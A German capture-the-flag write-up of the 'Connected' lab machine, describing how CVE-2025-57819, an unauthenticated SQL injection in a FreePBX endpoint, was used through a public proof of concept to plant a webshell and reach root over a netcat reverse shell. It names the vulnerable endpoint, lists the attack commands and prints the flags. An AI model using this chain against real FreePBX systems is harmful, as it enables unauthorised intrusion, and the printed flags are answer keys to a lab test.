## 🎯 Übersicht
- **Maschine:** Connected
- **Betriebssystem:** Sangoma Linux (CentOS 7 basiert)
- **Schwierigkeitsgrad:** Easy/Medium
- **Schwachstelle:** CVE-2025-57819 (Unauthenticated SQL Injection in FreePBX)
- **Ergebnis:** Vollständiger Root-Zugriff (User & Root Flags erbeutet)

## 🔍 1. Reconnaissance (Aufklärung)
Zuerst wurde die Ziel-IP (`10.129.232.175`) mit Nmap gescannt:

```bash
nmap -sCV 10.129.232.175
```
Ergebnis:

    Port 22 (SSH): OpenSSH 7.4

    Port 80/443 (HTTP/HTTPS): Apache httpd 2.4.6 (CentOS) mit PHP 7.4.16

    Der Webserver leitete auf connected.htb weiter. Dies wurde in der /etc/hosts-Datei eingetragen.

Die Analyse der Webanwendung zeigte, dass es sich um eine FreePBX-Instanz handelt.

💥 2. Ausnutzung der Schwachstelle (Exploitation)

Die Maschine war anfällig für CVE-2025-57819, einer unauthentifizierten SQL-Injection im checkPasswordReminder-Endpunkt (/admin/ajax.php?module=userman&command=checkPasswordReminder).

Anstatt die SQL-Injection manuell auszunutzen, wurde ein öffentlicher Proof-of-Concept (PoC) verwendet, der die gesamte Angriffskette automatisiert:

    SQL-Injection: Erstellt einen neuen Admin-Benutzer oder injiziert einen Cronjob.

    Cronjob: Legt eine PHP-Webshell im Web-Verzeichnis ab.

    Webshell: Führt Befehle als Benutzer asterisk aus.

    Privilegieneskalation: Nutzt incron (Dateiüberwachung), um ein Skript als root auszuführen.

🛠️ Vorbereitung des Exploits

Da das System keine systemweiten pip-Installationen erlaubte, wurde eine virtuelle Python-Umgebung erstellt:
   
    ```bash
    python3 -m venv venv
    source venv/bin/activate
    pip install requests urllib3
    ```

🚀 Ausführung

Das Exploit-Skript wurde mit der Ziel-URL, der eigenen IP (tun0) und dem Listener-Port ausgeführt:
    
    ```bash
    python3 CVE-2025-57819.py connected.htb 10.10.16.96 4444

Gleichzeitig lauschte ein Netcat-Listener auf Port 4444:

    ```bash
    nc -lvnp 4444


Der Exploit führte die SQL-Injection erfolgreich durch, platzierte die Webshell und triggerte den Incron-Job. Innerhalb weniger Sekunden kam die Root-Shell auf dem Listener an.


🏁 3. Flags

Nach dem Erhalt der Root-Shell wurden die Flags ausgelesen:

    User Flag: 9edbce19b54df5e6b5cbc88765ccadaa

    Root Flag: 4e5a680e68c239b5198a1fa5826c0328












    
